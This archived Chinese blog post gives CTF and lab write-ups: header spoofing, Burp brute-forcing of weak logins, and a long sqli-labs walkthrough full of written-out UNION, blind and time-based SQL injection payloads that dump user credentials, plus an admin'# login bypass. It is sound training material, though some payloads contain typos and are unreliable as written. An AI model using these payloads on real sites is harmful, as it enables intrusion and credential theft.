---
title: Rois冬令营题解
author: MooSe
blog_name: MooSe的小窝
blog_url: https://mooseqaq.github.io/
source_url: https://mooseqaq.github.io/2024/03/30/Rois%E5%86%AC%E4%BB%A4%E8%90%A5%E9%A2%98%E8%A7%A3
published_at: '2024-03-30'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- CTF-Web 1
- Docker复现 1
- Linux 1
- Web-SSRF 1
- Web-awd 1
- Web-文件包含 1
- ctfshow 2
- 前端 2
- 数据库 1
- 文件包含 1
- 比赛 1
summary: Week 1Web1.vue-terminalhttp://117.50.180.151:3000/ 用到了一些比较基础的Linux命令：ls cd cat 首先获取next url /cd-t0-d1r 再将获取到的url添加到网页地址后面，继续进行下一个url的获取
  注意
license: 版权归原作者所有
content_hash: sha256:f2f24f710e48c5f9b7c84d7b263efdf2fe55e01e4bb0a5bcd0b0fada499f84e6
---

> **原文标题**：Rois冬令营题解
> **作者 / 博客**：MooSe（[MooSe的小窝](https://mooseqaq.github.io/)）
> **原文链接**：<https://mooseqaq.github.io/2024/03/30/Rois%E5%86%AC%E4%BB%A4%E8%90%A5%E9%A2%98%E8%A7%A3>
> **发布日期**：2024-03-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

MooSe2024-03-302024-07-08

# Week 1

## Web

### 1.vue-terminal

<http://117.50.180.151:3000/>

用到了一些比较基础的**Linux**命令：**ls cd cat**

- 首先获取next url **/cd-t0-d1r**

![image-20240224143412918](./images/01.webp)

- 再将获取到的**url**添加到网页地址后面，继续进行下一个url的获取

![image-20240224143615269](./images/02.webp)

- 注意！这里是f1ag，不是flag！！！卡了半天才发现。。。建议直接复制，不要手敲 以免眼睛一滑落入陷阱>_<

![image-20240224143928226](./images/03.webp)

- 类似的，同样将获取到的**url**添加到网页地址后面，并使用**cat** command

![image-20240224144117262](./images/04.webp)

- 最后就顺顺利利地拿到**flag**啦^_^(虽然简单，但是自己解决问题拿到标志之后还是会有小小的成就感！)

![image-20240224144227226](./images/05.webp)

算是跨出了第一步！！！

### 2.easy_PDD

[http://124.70.99.199:8100](http://124.70.99.199:8100/)
是兄弟就来砍一刀！
快分享给更多的人一起来砍价吧~
**一种基于ip的检测技术**

- 根据提示，与ip有关，可利用burpsuite来破解

#### 正确使用X-Forwarded-For

1.首先用bp拦截HTTP信息，并发送到repeater

![image-20240224222621851](./images/06.webp)

2.用**X-Forwarded-For**(简称XFF)进行ip检测

- 后加任意4个数字eg：1.1.1.1

**易错点**

1.注意：X-Forwarded-For不能换行写，不能改变请求包的格式！！！不然就会请求失败！（错了无数次才找到原因！）

例如：下面这个做法是错误的：

![image-20240224223009373](./images/07.webp)

- 这样会导致X-Forwarded-For请求失败，ip无法识别

2.注意**格式**，一般要留两行空行！！！

例如：下面这个做法是错误的：

![image-20240224223547767](./images/08.webp)

- 这样做会导致bp卡在这个界面无法加载！！！

而正确做法应该这样：

![image-20240224223639195](./images/09.webp)

#### 使用intruder短时间内发出大量请求

- 发送到intruder后添加§

![image-20240224224000545](./images/10.webp)

- 设置payload

![image-20240224224034869](./images/11.webp)

- 最后短时间内发出大量请求，获得flag

![image-20240224224252600](./images/12.webp)

![image-20240224224314149](./images/13.webp)

### 3.ez_maze

<http://124.70.99.199:8200/>
你能通关大土豆写的网页迷宫吗？

#### 解法一

刚拿到这道题的时候，觉得很有趣，居然没两下就给玩儿通关了！而且因为第一次通关的时候忘记复制**flag**了，于是又玩了一遍，立马又通关了一次~（可能是我的电脑比较好操作）

#### 解法二

非常抽象的做法，偶然间按倒回车键，发现撞墙框框重新弹了一遍，操作如下：

- 鼠标移至红点
- 按下回车键

居然就拿到了**flag**了，像个小bug

#### 解法三

1.首先查看**源代码**：

- 直接右键 查看源代码
- 键入**Ctrl**+**U**
- 在网页地址前加上view-source:

![image-20240224151604363](./images/14.webp)

2.接下来按**F12**打开控制台

- **附**：如果所以快捷键都被禁掉了，可以先打开任意一个网页，先开控制台，再输入**url**即可

![image-20240224151630522](./images/15.webp)

3.最后在控制台输入**flag**，就可以拿到flag啦

![image-20240224151644507](./images/16.webp)

#### 解法四

1.同理解法三先从网页前端取得源代码，将其复制到VScode

![image-20240224151928594](./images/17.webp)

2.用Ctrl+F搜索flag后，发现有对flag定义常量和三目运算符

![image-20240224152208552](./images/18.webp)

3.将0x2改为0x0，重新生成网页（记得改成html格式）

![image-20240224152515327](./images/19.webp)

4.接触白点就可以获取**flag**啦

![](./images/20.webp)

### 4.HTTP_Challenge

[<http://124.70.99.199:8300]>

![image-20240224171256293](./images/21.webp)

根据题目要求

1.get传参变量ROIS=405

- 打开buepsuite直接在url后加**?ROIS=405**

2.POST传参变量Vegetables=Potato

- 右键点击修改请求方式

![image-20240224202052816](./images/22.webp)

- 右栏这边ROIS会跑到post这边！！！需要手动修改！

  ![](./images/23.webp)
- 接下来再填入**POST**键值对

![image-20240224202431736](./images/24.webp)

卡了两个小时的点！！！，bp小bug？要记得手动修改参数！！！不然就会失败 \>_</

3.用管理员的身份登录

- 使用burpsuite，在cookie中找到character=guest，将把guest改成admin

![image-20240224202610064](./images/25.webp)

4.更改IP访问

- 添加**X-Forwarded-For:127.0.0.1**

![image-20240224202926670](./images/26.webp)

5.更改浏览器登陆：ROISRrowser

- **useragent:ROISBrowser**

![image-20240224203141849](./images/27.webp)

6.最后就能顺利获得flag了

![image-20240224203434232](./images/28.webp)

## 极客大挑战

[极客大挑战 2019]Http<https://buuoj.cn/challenges#[%E6%9E%81%E5%AE%A2%E5%A4%A7%E6%8C%91%E6%88%98%202019]Http>

- 首先打开环境

![image-20240225082711025](./images/29.webp)

- 没发现有啥有用的信息，查看一下源代码

![image-20240225082848132](./images/30.webp)

- 发现有一个链接，在源代码中可以打开

![image-20240225082824826](./images/31.webp)

- 打开链接访问

![image-20240225083631484](./images/32.webp)

(这里遇到了一些小问题，就是 goole浏览器出了些状况，打不开这里链接，而Microsoft虽然能打开但是没装插件，不能用bp拦截。最后解决方案是在Microsoft上安装插件，就能继续使用了)

- 它需要我们从<https://www.Sycsecret.com来访问它，所以要进行伪造来绕过了：用bp抓包发送给重发器进行伪造>

  ![image-20240225083537219](./images/33.webp)

![image-20240225083724661](./images/34.webp)

页面显示说请使用用**Syclover** browser，也就是又要伪造浏览器

- 所以这里可以修改User-Agent：Syclover

![image-20240225083928175](./images/35.webp)

![image-20240225084036291](./images/36.webp)

这里页面又显示要求从当地ip访问

- 所以我们可以利用XFF来修改ip

![image-20240225084210413](./images/37.webp)

- 最后就获得flag啦

![image-20240225084247817](./images/38.webp)

最后提交就可以了（这个flag是图片，复制不了，还得一个一个手敲doge）

![image-20240225082411858](./images/39.webp)

## 攻防世界

### 1.view_source

题目来源:Cyberpeace-n3k0

题目描述:

X老师让小宁同学查看一个网页的源代码，但小宁同学发现鼠标右键好像不管用了。

题目场景:

[http://61.147.171.105:65344](http://61.147.171.105:65344/)

这道题考察如何查看网页源代码（在右键被禁的情况下）

- 打开网页源代码后发现，有一串被注释掉的长得很像flag的代码

![image-20240225224707718](./images/40.webp)

- 输入一试，还真是flag（属于非常easy的题目）

补充一下几个获取源代码的方法：

- 直接右键 查看源代码
- 键入**Ctrl**+**U**
- 在网页地址前加上**view-source:**

### 2..robots

题目来源:Cyberpeace-n3k0

题目描述:

X老师上课讲了Robots协议，小宁同学却上课打了瞌睡，赶紧来教教小宁Robots协议是什么吧。

题目场景:

[http://61.147.171.105:61237](http://61.147.171.105:61237/)

- 首先获取场景后发现是个空白页面，根据提示搜一下robots协议

![image-20240225225934734](./images/41.webp)

![image-20240225230352807](./images/42.webp)

- 可以看出robots协议主要内容就是查看一个站点根目录是否存在robots.txt文件，我们尝试输入：

![image-20240225225956454](./images/43.webp)

- 发现成功进入下一个页面，它提示我们flag在f1ag_1s_h3re.php这个文件中，在url后添加f1ag_1s_h3re.php进入后得到flag，如图：

![image-20240225230007765](./images/44.webp)

![image-20240225230051180](./images/45.webp)

![image-20240225230109733](./images/46.webp)

### 3.backup

题目来源:Cyberpeace-n3k0

题目描述:

X老师忘记删除备份文件，他派小宁同学去把备份文件找出来,一起来帮小宁同学吧！

题目场景:

[http://61.147.171.105:51203](http://61.147.171.105:51203/)

- 首先获取题目场景，显示如下

![image-20240225230810048](./images/47.webp)

- 没啥思路，搜一下index.php的备份文件看看吧

![image-20240225231326547](./images/48.webp)

- **尝试在URL后面，依次输入常见的文件备份扩展名：“.git” 、“.svn”、“ .swp”“.~”、“.bak”、“.bash_history”、“.bkf” **
- 发现只有index.php.bak有反应，且会自动下载一个文件

![image-20240225230840036](./images/49.webp)

![image-20240225231015307](./images/50.webp)

- 选择一个应用打开文件

![image-20240225231039788](./images/51.webp)

- 发现**flag**就在文件里面！

![image-20240225230946688](./images/52.webp)

### 4.cookie

题目来源:Cyberpeace-n3k0

题目描述:

X老师告诉小宁他在cookie里放了些东西，小宁疑惑地想：‘这是夹心饼干的意思吗？’

题目场景:

[http://61.147.171.105:51998](http://61.147.171.105:51998/)

- 首先获取场景，页面如下

![image-20240225232029436](./images/53.webp)

- 我们知道，cookie是用来记住我们的登陆信息的
- 这里尝试用bp抓包一下HTTP

![image-20240225232530698](./images/54.webp)

- 发现cookie的信息为：look-here=**cookie.php**

![image-20240225232604268](./images/55.webp)

- 这里尝试了半天才发现应该把**cookie.php** 放到请求头里

![image-20240225232624697](./images/56.webp)

- 发送后发现页面改变

![image-20240225232641262](./images/57.webp)

- 查看原始http，flag就跑出来啦

![image-20240225232709645](./images/58.webp)

### 5.disabled_button

题目来源:Cyberpeace-n3k0

题目描述:

X老师今天上课讲了前端知识，然后给了大家一个不能按的按钮，小宁惊奇地发现这个按钮按不下去，到底怎么才能按下去呢？

题目场景:

[http://61.147.171.105:65164](http://61.147.171.105:65164/)

- 首先进入场景

![image-20240225233351426](./images/59.webp)

- 提示和前端知识有关，查看一下源代码

![image-20240225233408780](./images/60.webp)

- 打开hackbar，可以看到因为disabled存在导致按钮点不开

![image-20240225234835682](./images/61.webp)

- 直接删去disabled

![image-20240225234922098](./images/62.webp)

- 这样就能点开按钮获得flag了

![image-20240226124446571](./images/63.webp)

### 6.get_post

题目来源:网络和平-n3k0

题目描述:

X老师告诉小宁同学HTTP通常使用两种请求方法，你知道是哪两种吗？

题目场景:

[http://61.147.171.105:65170](http://61.147.171.105:65170/)

首先我们知道，HTTP最常用的两种请求方法是GET和POST，那么下面就用bp来抓包一下

![image-20240226124644535](./images/64.webp)

- 打开bp，在GET后面加上**？a=1**
- 或者直接在右侧栏里添加查询变量

![image-20240226124819063](./images/65.webp)

- 接下来再以POST方式请求另一个变量

![image-20240226124909328](./images/66.webp)

**注：**

- 如果直接加POST变量，别忘了手动加上**content type**
- 建议直接右键更改修改方式，好处在于可以自动补全**content type**

![image-20240226125110121](./images/67.webp)

- 在右栏修改查询参数和主体参数（小漏洞，a的值跑到了POST的地方）

![image-20240226125309245](./images/68.webp)

- 这样子就可以获得flag了

![image-20240226125343778](./images/69.webp)

### 7.ICS-06型

题目来源:XCTF公司

题目描述:

云平台报表中心收集了设备管理基础服务的数据，但是数据被删除了，只有一处留下了入侵者的痕迹。

题目场景:

[http://61.147.171.105:57244](http://61.147.171.105:57244/)

- 获取场景后发现页面都点不了，除了这个报表中心

![image-20240226130946767](./images/70.webp)

- 进入报表中心后 注意到url里有个id=1

![image-20240226131046830](./images/71.webp)

- 尝试用bp抓包后进行爆破

![image-20240226131129577](./images/72.webp)

![image-20240226131157417](./images/73.webp)

- 发现在id=2333时长度变化

![image-20240226130649706](./images/74.webp)

- 输入id=2333后获得flag

![image-20240226130700108](./images/75.webp)

### 8.培训-WWW-机器人

题目来源:

题目描述:暂无

题目场景:

[http://61.147.171.105:54284](http://61.147.171.105:54284/)

- 获取场景

![image-20240226131801954](./images/76.webp)

- 感觉很眼熟？和之前robots协议那题很像，于是在url后加上**/robots.txt**

![image-20240226131749394](./images/77.webp)

- 进入下一个网页，提示用**/fl0g.php**

![image-20240226132138786](./images/78.webp)

- 将其加到url后面

![image-20240226131822424](./images/79.webp)

- 打开网页后即可获取flag

![image-20240226131840494](./images/80.webp)

### 9.weak_auth

题目来源:网络和平-n3k0

题目描述:

小宁写了一个登陆验证页面，随手就设了一个密码。

题目场景:

[http://61.147.171.105:60473](http://61.147.171.105:60473/)

- 获取场景，进入一个登陆界面，先任意输入一段账号密码

![image-20240226134543182](./images/81.webp)

- 弹出提示框，以**admin**的身份登陆

![image-20240226134554511](./images/82.webp)

- 也就是在提示：用户名为**admin**，接下来再找出密码就可以了

![image-20240226134615912](./images/83.webp)

- 密码没有思路，尝试一下用bp进行爆破

**Tips**

- 这里最好最好1.**先**开启burp，2.**然后**再打开bp拦截，输入任意一段密码 3.最后点击**login**！
- 这样子的话 拦截到的就是以“用户名admin，密码任意先敲一段”的登陆网页

![image-20240226134657116](./images/84.webp)

![image-20240226134316944](./images/85.webp)

- 不要在登陆界面用burp进行拦截 因为这样子的话无法录入用户名和密码，就不好对密码进行修改爆破
- 如果先开启bp拦截，再点burp的话，立马就会被拦截 而且是没有用户名和密码信息的状态！如下：

![image-20240226134801113](./images/86.webp)

- 而如果带有用户名和密码信息，则如下：

![image-20240226134925153](./images/87.webp)

- 下面我们只要对密码进行爆破就好了

![image-20240226134248586](./images/88.webp)

- 这里用了一下一个“常用密码‘’的文件（网上随便找的一个）

![image-20240226135012950](./images/89.webp)

- 爆破后对比长度，发现以123456为password时可以成功登陆网页，获取flag

![image-20240226134217356](./images/90.webp)

### 10.baby_web

题目来源:

题目描述:

想想初始页面是哪个

题目场景:

[http://61.147.171.105:55199](http://61.147.171.105:55199/)

- 进入场景后发现只有HELLO WORLD

![image-20240226141549766](./images/91.webp)

- 查阅一下资料：初始页面与**index.php**有关，于是输入index.php

![image-20240226140925748](./images/92.webp)

- 发现还是没反应，试一下用bp抓包

![image-20240226141341346](./images/93.webp)

- 在bp里将1.php改为**index.php**

![image-20240226141355966](./images/94.webp)

- 欸，有变化了

![image-20240226141417890](./images/95.webp)

- 查看原始HTTP，找到flag

![image-20240226141432758](./images/96.webp)

# Week 2

## SQL注入靶场[sqli-labs]

### less-1

#### 1.1首先判断是否存在sql注入

- 进入靶场后，可以看到有以下提示：

![image-20240305143159720](./images/97.webp)

- 于是用id=1来尝试（记得加上“？“，必须要英文的问号！！！）

![image-20240305143304897](./images/98.webp)

##### 可以观察到，随着id值的改变，查询到的内容也在不断变化

![image-20240305143348584](./images/99.webp)

![image-20240305143441434](./images/100.webp)

![image-20240305143450727](./images/101.webp)

![image-20240305143500392](./images/102.webp)

![image-20240305143508416](./images/103.webp)

![image-20240305143518899](./images/104.webp)

![image-20240305143526211](./images/105.webp)

![image-20240305143534688](./images/106.webp)

![image-20240305143542052](./images/107.webp)

- 一直到id=14都有内容

![image-20240305143619221](./images/108.webp)

![image-20240305143629088](./images/109.webp)

##### 接下来我们来判断sql语句是否拼接，并且是字符型还是数字型

- 输入`?id=1'`

![image-20240305145852455](./images/110.webp)

- 尝试`?id=1'--+`

![image-20240305150035968](./images/111.webp)

可以根据结果指定是**字符型**且**存在sql注入漏洞**。

- 因为该页面存在回显，所以我们可以使用联合查询。

**联合查询**就是两个sql语句一起查询

- 两张表具有相同的列数
- 且字段名是一样的。

#### 1.2 联合注入

##### **第一步：**判断出列数

首先我们需要知道表格有几列

- 如果显示正常就是没有超出列数，
- 如果报错就是超过列数。

用`?id=1' order by 1--+`来判断：

![image-20240305150345965](./images/112.webp)

![image-20240305150352473](./images/113.webp)

- 发现从1到3都显示正常，而到了4时报错，说明列数为3

##### **第二步：**爆出显示位

就是看看表格里面那一列是在页面显示的。

通过下面代码来判断：

```
?id=-1'union select 1,2,3--+
```

![image-20240305150822674](./images/114.webp)

- 可以看到是第二列和第三列里面的数据是显示在页面的。

##### **第三步：**获取当前数据库名

- 这里涉及mysql数据库的一些函数

通过下面代码来获取：

```
?id=-1' union select 1,database(),version()--+
```

![image-20240305151217952](./images/115.webp)

- 通过结果知道当前数据名是**security**,版本是5.7.26。

---

其实这一题用不到版本，所以这样子就可以了

```
?id=-1' union select 1,database(),3--+
```

![image-20240305152727865](./images/116.webp)

---

当然了，这样子也可以：

```
?id=-1' union select 1,2,database() --+
```

![image-20240305152841700](./images/117.webp)

各种方法都尝试一遍，多敲多尝试！增进印象 加深理解！！！

---

**注意**：（重点）

易错处：dat**a**base不要打成datebase，并且这里不用加s

##### **第四步：** 爆表

通过下面代码来爆表：

```
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
```

- **information_schema.tables**表示该数据库下的**tables表**
- 点”**.**“表示下一级
- where后面是条件
- group_concat()是将查询到结果连接起来

如果不用group_concat查询到的只有user。

- 该语句的意思是查询information_schema数据库下的tables表里面且table_schema字段内容是security的所有table_name的内容。也就是下面表格user和passwd。

![img](./images/118.webp)

结果如下：

![image-20240305152222835](./images/119.webp)

##### **第五步：**爆字段名

我们通过sql语句查询知道当前数据库有四个表

- 根据表名知道可能用户的账户和密码是在**users**表中
- 接下来我们就是得到该表下的字段名以及内容。

```
?id=-1'union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'--+
```

该语句的意思是查询**information_schema数据库**下的**columns表**里面且table_users字段内容是users的所有column_name的内r容。

- 注意table_name字段不是只存在于tables表，也是存在columns表中。表示所有字段对应的表名。

![image-20240305152453141](./images/120.webp)

**第六步：**获取字段内容

通过上述操作可以得到两个敏感字段就是username和password,接下来我们就要得到该字段对应的内容。

- 可以通过一个id可以隔一下账户和密码

```
?id=-1' select 1,2,group_concat(username,id,password) from users--+
```

![image-20240305230253065](./images/121.webp)

- 也可以将账户和密码分开来查询

```
?id=-1' union 1,group_concat(username),group_concat(password) from users--+
```

![image-20240305230411377](./images/122.webp)

#### 总结

- 已知题目为get传参(若题目未给出，可以用bp拦截来判断)
- 通过测试可以判断出是单引号闭合，开始注入
- `?id=1' order by 4 --+`：通过这段代码判断出字段数为3
- `?id=1' and 1=2 union select 1,2,database() --+`：爆出**数据库名**
- `?id=1' and 1=2 union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+`：爆出所有**表名**
- `?id=1' and 1=2 union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'--+`：爆出一个表中的所有**字段名**
- `?id=1' and 1=2 union select 1,(select group_concat(password) from security.users) ,(select group_concat(username) from security.users) --+`爆出用户名和密码

### less-2

#### 判断注入类型

```
?id=1
```

![image-20240305231014881](./images/123.webp)

```
?id=1'
```

![image-20240305231048716](./images/124.webp)

---

#### 判断列数

```
?id=1 order by 3
```

![image-20240305231215555](./images/125.webp)

```
?id=1 order by 4
```

![image-20240305231201072](./images/126.webp)

- 说明列数为3

---

```
?id=-1 union select 1,2,3
```

或者

```
?id=-1 and 1=2 union select 1,2,3 --+
```

![image-20240305231645624](./images/127.webp)

---

#### 爆出数据库名

```
?id=-1 union select 1,database(),version()
```

或者：

```
?id=-1 and 1=2 union select 1,database(),version()--+
```

![image-20240305232011512](./images/128.webp)

- 得到数据库名**security**

---

#### 爆出表名

```
?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'
```

或者:

```
?id=-1 and 1=2 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'--+
```

易错：最后是**table_schema** ,不是table_name!!!

![image-20240305232901610](./images/129.webp)

- 得到表名**users**

---

#### 爆出字段名

```
?id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'
```

或者：

```
?id=-1 and 1=2 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'--+
```

![image-20240305233920005](./images/130.webp)

- 得到字段名**column_name**

---

#### 爆出用户名和密码

```
?id=-1 union select 1,group_concat(username),group_concat(password) from users
```

或者：

```
?id=-1 and 1=2 union select 1,group_concat(username),group_concat(password) from users--+
```

![image-20240305234446149](./images/131.webp)

- 最后就可以获取用户名和密码

### less-3

```
?id=1
```

![image-20240306152953984](./images/132.webp)

---

```
?id=1'
```

![image-20240306153011413](./images/133.webp)

![image-20240306153115135](./images/134.webp)

```
?id=1\
```

![image-20240306153052758](./images/135.webp)

---

```
?id=1') and 1=1 --+
```

![image-20240306153203643](./images/136.webp)

```
?id=1') and 1=2 --+
```

![image-20240306153215792](./images/137.webp)

---

```
?id=1') order by 3 --+
```

![image-20240306151400548](./images/138.webp)

```
?id=1') order by 4 --+
```

![image-20240306151432985](./images/139.webp)

---

```
?id=-1') union select 1,2,3 --+
```

![image-20240306151531735](./images/140.webp)

---

```
?id=-1') union select 1,database(),version()--+
```

![image-20240306151611346](./images/141.webp)

---

```
?id=-1') union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'--+
```

![image-20240306151808507](./images/142.webp)

---

```
?id=-1') union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'--+
```

![image-20240306152305093](./images/143.webp)

---

```
?id=-1') union select 1,group_concat(username),group_concat(password) from users--+
```

![image-20240306152931363](./images/144.webp)

#### 总结

```
?id=1') --+
```

```
?id=1') order by 3--+
```

```
?id=-1') union select 1,2,3--+
```

```
?id=-1') union select 1,database(),version()--+
```

```
?id=-1') union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'--+
```

```
?id=-1;) union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'--+
```

```
?id=-1') union select 1,group_concat(username),group_concat(password) from users--+
```

### less-4

```
?id=1
```

![image-20240306165207076](./images/145.webp)

```
?id=1'
```

```
?id=1\
```

![image-20240306195500030](./images/146.webp)

```
?id=1") --+
```

易错：是**双引号** 不是两个单引号！！！

![image-20240306195533996](./images/147.webp)

---

```
?id=1") order by 3--+
```

![image-20240306171540138](./images/148.webp)

```
?id=1") order by 4 --+
```

![image-20240306171503084](./images/149.webp)

---

```
?id=-1") union select 1,2,3 --+
```

![image-20240306171637266](./images/150.webp)

---

```
?id=-1") union select 1,database(),version()--+
```

![image-20240306171744414](./images/151.webp)

---

```
?id=-1") union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
```

![image-20240306171947698](./images/152.webp)

---

```
?id=-1") union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'--+
```

![image-20240306172230656](./images/153.webp)

---

```
?id=-1") union select 1,group_concat(username),group_concat(password) from users--+
```

![image-20240306172522272](./images/154.webp)

---

#### 总结

```
?id=1") order by 3--+
?id=-1") union select 1,2,3--+
?id=-1") union select 1,database(),version()--+
?id=-1") union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
?id=-1") union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'--+
?id=-1") union select 1,2,group_concat(username ,id , password) from users--+
```

### less-5

```
?id=1
```

![image-20240306195205491](./images/155.webp)

```
?id=1\
```

![image-20240306195317488](./images/156.webp)

```
?id=1' --+
```

![image-20240306195152246](./images/157.webp)

---

#### 判断数据库长度

- 利用**length()**函数获取数据库名的长度

```
?id=1' and length((select database()))>7--+
```

![image-20240306195128491](./images/158.webp)

```
?id=1' and length((select database()))>8--+
```

![image-20240306195139567](./images/159.webp)

- 除了用”**>**“,还可以用”**<**“和”**=**“来判断
- 例如数据库是haha那么length()就是4

---

- 判断列数

```
?id=1' order by 3 --+
```

![image-20240306202657353](./images/160.webp)

```
?id=1' order by 4 --+
```

![image-20240306202838253](./images/161.webp)

- 故字段数为3，有3列

---

`?id=1'and length((select group_concat(table_name) from information_schema.tables where table_schema=database()))>13--+`

- 判断所有表名字符长度。

`?id=1'and ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,1))>99--+`

- 逐一判断表名

`?id=1'and length((select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))>20--+`

- 判断所有字段名的长度

`?id=1'and ascii(substr((select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'),1,1))>99--+`

- 逐一判断字段名。

`?id=1' and length((select group_concat(username,password) from users))>109--+`

- 判断字段内容长度

`?id=1' and ascii(substr((select group_concat(username,password) from users),1,1))>50--+`

- 逐一检测内容。

### less-6

第六关和第五关是差不多

- 根据页面报错信息可以猜测id参数是**双引号**
- 只需将第五关的**单引号**换成双引号就可以了。

### less-7

第七关当在输入id=1,页面显示you are in…

- 当我们输入id=1’时显示报错，但是没有报错信息
- 当我们输入id=1”时显示正常

所以我们可以断定参数id是单引号字符串。

- 因为单引号破坏了他原有语法结构。
- 然后输入id=1’–+时报错，这时候我们可以输入id=1’)–+发现依然报错
- 试试是不是双括号输入id=1’))–+，发现页面显示正常。
- 下面的过关手法和前面就一样了 布尔盲注

### less-8

第八关和第五关一样

- 只不过第八关没有报错信息
- 但是有you are in..进行参照。
- id参数是一个**单引号字符串**。

### less-9

第九关会发现我们不管输入什么页面显示的东西都是一样的

- 这个时候布尔盲注就不适合我们用
- 布尔盲注适合页面对于错误和正确结果有不同反应。

如果页面一直不变这个时候我们可以使用**时间注入**，时间注入和布尔盲注两种没有多大差别

- 只不过时间盲注多了if函数和sleep()函数。if(a,sleep(10),1)
- 如果a结果是真的，那么执行sleep(10)页面延迟10秒
- 如果a的结果是假，执行1，页面不延迟。
- 通过页面时间来判断出id参数是单引号字符串。

`?id=1' and if(1=1,sleep(5),1)--+`

- 判断参数构造。
  `?id=1'and if(length((select database()))>9,sleep(5),1)--+`
  - 判断数据库名长度

`?id=1'and if(ascii(substr((select database()),1,1))=115,sleep(5),1)--+`

- 逐一判断数据库字符

`?id=1'and if(length((select group_concat(table_name) from information_schema.tables where table_schema=database()))>13,sleep(5),1)--+`

- 判断所有表名长度

`?id=1'and if(ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),1,1))>99,sleep(5),1)--+`

- 逐一判断表名

`?id=1'and if(length((select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))>20,sleep(5),1)--+`

- 判断所有字段名的长度

`?id=1'and if(ascii(substr((select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'),1,1))>99,sleep(5),1)--+`

- 逐一判断字段名。

`?id=1' and if(length((select group_concat(username,password) from users))>109,sleep(5),1)--+`

- 判断字段内容长度

`?id=1' and if(ascii(substr((select group_concat(username,password) from users),1,1))>50,sleep(5),1)--+`

- 逐一检测内容。

### less10

第十关和第九关一样

- 只需要将单引号换成双引号。

### less11

从第十一关开始，可以发现页面就发生变化了，

- 是账户登录页面。

那么注入点就在输入框里面。

- 前十关使用的是get请求，参数都体现在url上面
- 而从十一关开始是post请求，参数是在表单里面。

  我们可以直接在输入框进行注入就行。并且参数不在是一个还是两个。根据前面的认识我们可以猜测sql语句。大概的形式应该是这样username=参数 and password=参数 ，只是不知道是字符型还是整数型。

当我们输入1时出现错误图片

![image-20240309210846805](./images/162.webp)

当我们输入1’,出现报错信息。根据报错信息可以推断该sql语句username=’参数’ and password=’参数’

![image-20240309210904139](./images/163.webp)

知道sql语句我们可以构造一个恒成立的sql语句，看的查询出什么。这里我们使用–+注释就不行，需要换成#来注释， 这个就和我们第一关是一样了。使用联合注入就可以获取数据库信息。

![image-20240309210920894](./images/164.webp)

![image-20240309210930483](./images/165.webp)

### less-12

当我们输入1’和1时候页面没有反应

![image-20240309210955156](./images/166.webp)

当我们输入1”的时候页面出现报错信息，就可以知道sql语句是双引号且有括号。

![image-20240309211008605](./images/167.webp)

![image-20240309211014966](./images/168.webp)

那么我们可以构造下面语句进行sql注入。

```
1" ) or 1=1 #判断是否存在sql注入。

1" ) union select 1,2#
```

![image-20240309211033476](./images/169.webp)

### less-13

十三关和十二关差不多

- 只需要将双引号换成单引号。

### less-14

十四关和十一关差不多

- 只需要将单引号换成双引号。

### less-15

第十五关和第十一关一样

- 只是不产生报错信息
- 这就是明显的布尔盲注
- 因为还有错误页面和正确页面进行参考。

### less-16

第十六关和十二关一样，需要布尔盲注。

### less-17

### less-18

### less-19

### less-20

## Web

### DVWA

[http://124.70.99.199:1111](http://124.70.99.199:1111/)

这是一个DVWA靶场！账号是**admin**，密码是什么？你猜猜？
该靶场的flag就是密码经过md5加密后的字符串，格式如下：
ROIS{md5加密后的字符串}

- 首先打开网址，进入一个登录界面

![image-20240227224043270](./images/170.webp)

- 我们来使用bp抓包
- 小技巧：先打开bp，后开启拦截，最后点login拦截

![image-20240227224127832](./images/171.webp)

![image-20240227224154363](./images/172.webp)

![image-20240227224214213](./images/173.webp)

- 将拦截到的HTTP发送到intruder进行爆破

![image-20240227224337934](./images/174.webp)

- 首先对**password**和**user_token**添加payload

![image-20240227224410186](./images/175.webp)

- 由于是含user_token的弱密码爆破，所以选用**Pitchfork**作为攻击类型

![image-20240227224444109](./images/176.webp)

- 导入密码字典

![image-20240227224527487](./images/177.webp)

- Payload2类型用**Recursive grep**

![image-20240227224604892](./images/178.webp)

- 重点：这里有个小坑，必须开启重定向才能找到token值
- 所以设置一个跟随重定向

![image-20240227224637209](./images/179.webp)

- 添加value值

![image-20240227224742006](./images/180.webp)

- 将刚刚复制的payload粘贴到这里

![image-20240227224855887](./images/181.webp)

- **创建一个新的资源池，最大并发请求数为1**

![image-20240227224938640](./images/182.webp)

- 最后进行爆破就行了

![image-20240227231136153](./images/183.webp)

- 成功进入界面，密码为password，将其进行md5加密

![image-20240227231242926](./images/184.webp)

- 经过尝试，发现flag为32位小写字符串

![image-20240227231336478](./images/185.webp)

### SQL注入小测试-easy

- 提示我们以admin为用户名登录
- 但是没有给出密码 需要另想办法

![image-20240310091731425](./images/186.webp)

- 于是我们用SQL注入里的小技巧进行登陆
- admin后面加上**’**，**构造闭合**
- 再加上一个**#**，注释掉后面的内容 相当于跳过了对密码的识别

![image-20240310091831742](./images/187.webp)

![image-20240310091833050](./images/188.webp)

- 相当于只让它识别到我们以“admin”为用户名登陆
